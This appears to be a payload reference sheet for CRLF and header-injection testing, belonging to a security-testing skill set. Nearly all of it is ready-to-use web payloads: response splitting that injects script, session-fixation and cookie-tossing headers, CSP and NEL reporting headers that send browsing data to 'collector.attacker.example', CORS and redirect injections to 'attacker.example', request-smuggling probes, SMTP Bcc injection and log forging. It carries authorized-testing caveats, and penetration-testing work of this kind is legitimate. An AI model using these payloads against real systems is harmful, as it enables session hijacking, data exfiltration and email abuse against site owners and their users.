# CRLF & Header Injection — Payload Arsenal

Companion to [SKILL.md](SKILL.md) and [bypasses.md](bypasses.md). Authorized testing only. Replace `attacker.example` / `collector.attacker.example` with HTTPS hosts you control, use unique markers and short lifetimes.

## 1. Marker probes

```text
%0d%0aX-Crlf-Test:%20marker123
%0aX-Crlf-Test:%20marker123
%0dX-Crlf-Test:%20marker123
%00%0d%0aX-Crlf-Test:%20marker123
%0d%0a%20X-Crlf-Test:%20marker123
/%0d%0aX-Crlf-Test:%20marker123
/%0d%0aX-Crlf-Test:%20marker123/..%2f
```

## 2. Response splitting (HTTP/1.1)

```text
%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(document.domain)</script>
%0aContent-Type:%20text/html%0a%0a<script>alert(document.domain)</script>
%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2019%0d%0a%0d%0a<html>marker</html>
```

In the last line `<html>marker</html>` is 19 bytes, matching its `Content-Length: 19`. Recompute the length if you change the marker.

## 3. Cookies and session

```text
%0d%0aSet-Cookie:%20crlf_poc=1;%20Path=/
%0d%0aSet-Cookie:%20session=ATTACKER_PRELOGIN_ID;%20Path=/;%20Secure;%20HttpOnly;%20SameSite=Lax
%0d%0aClear-Site-Data:%20%22cookies%22,%20%22storage%22%0d%0aSet-Cookie:%20session=ATTACKER_PRELOGIN_ID;%20Path=/;%20Secure;%20HttpOnly;%20SameSite=Lax
%0d%0aSet-Cookie:%20crlf_poc=1;%20Domain=.example.com;%20Path=/     # cookie tossing to sibling subdomains
```

## 4. Header-only impacts (Heyes 2026-12-17)

```text
# Link-header CSS (Firefox)
Link: <data:text/css,html:after{content:"PWND!";font-size:400px;color:red;}>; rel="StyleSheet"

# Reflected -> persistent via No-Vary-Search (Chrome)
No-Vary-Search: params
Cache-Control: max-age=300

# CSP report-sample exfiltration of inline script prefixes
Reporting-Endpoints: ep="https://collector.attacker.example/collect"
Content-Security-Policy-Report-Only: script-src 'none' 'report-sample'; report-to ep

# Trusted Types report-only: strings reaching DOM sinks
Reporting-Endpoints: ep="https://collector.attacker.example/collect"
Content-Security-Policy-Report-Only: require-trusted-types-for 'script'; report-to ep

# Connection URL logger (Chrome)
Reporting-Endpoints: ep="https://collector.attacker.example/collect"
Connection-Allowlist-Report-Only: ();report-to=ep

# NEL request logger (Chrome) -- PoC with a short max_age, then clear with max_age 0
Report-To: {"group":"collect","max_age":300,"endpoints":[{"url":"https://collector.attacker.example/nel"}]}
NEL: {"report_to":"collect","max_age":300,"include_subdomains":false,"success_fraction":1.0,"failure_fraction":1.0}
```

The research used `max_age` 2147483647 (the largest accepted value) to show persistence; do not do that on a real target. The collector must be HTTPS and answer CORS preflight.

URL-encoded form of the NEL pair for a query-string sink:

```text
%0d%0aReport-To:%20%7B%22group%22:%22collect%22,%22max_age%22:300,%22endpoints%22:%5B%7B%22url%22:%22https://collector.attacker.example/nel%22%7D%5D%7D%0d%0aNEL:%20%7B%22report_to%22:%22collect%22,%22max_age%22:300,%22include_subdomains%22:false,%22success_fraction%22:1.0,%22failure_fraction%22:1.0%7D
```

## 5. Content-Type and Content-Encoding

```text
%0d%0aContent-Type:%20text/html;x="          # Chrome joins duplicate Content-Type; unclosed quote accepted
%0d%0aContent-Type:%20text/html;%20charset=ISO-2022-JP
%0d%0aContent-Encoding:%20br                   # body must start with the crafted brotli stream
%0d%0aContent-Encoding:%20deflate              # raw-deflate fallback; see hackvertor/response-header-injection
```

Generate compressed streams with the tools in https://github.com/hackvertor/response-header-injection rather than by hand.

## 6. Redirect and CSP

```text
%0d%0aLocation:%20https://attacker.example/
%0d%0aContent-Security-Policy:%20default-src%20*%20'unsafe-inline'
%0d%0aAccess-Control-Allow-Origin:%20https://attacker.example%0d%0aAccess-Control-Allow-Credentials:%20true
```

The CORS pair only matters if the injected response itself carries sensitive data to a credentialed cross-origin fetch; see `godmode-cors`.

## 7. Request-side (upstream) probes

```text
/x%20HTTP/13.37%0d%0aX:%20y
/x%0d%0aTransfer-Encoding:%20x%0d%0aX:%20y
/x%0d%0aExpect:%20y%0d%0aX:%20y
```

Stop at the status-code difference; further desync work belongs to `godmode-request-smuggling` with approval.

## 8. SMTP / email headers

```text
tester@yourdomain.example%0d%0aBcc:%20tester2@yourdomain.example
tester@yourdomain.example%0aBcc:%20tester2@yourdomain.example
Subject%0d%0aBcc:%20tester2@yourdomain.example
Test%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<b>marker</b>
tester@yourdomain.example%0d%0aRCPT%20TO:<tester2@yourdomain.example>     # SMTP command layer (Netty CVE-2025-59419 class)
```

Only ever add recipients you own.

## 9. Logs

```text
user=alice%0d%0a2026-12-31T00:00:00Z%20INFO%20login%20success%20user=admin
user=alice%1b[2J                 # ANSI escape (terminal log viewers)
```

## Sources

- Heyes 2026-12-17; Stacey and Righi 2026-08-05; NVD CVE-2025-0825 and CVE-2025-59419; PayloadsAllTheThings CRLF Injection (links in SKILL.md).
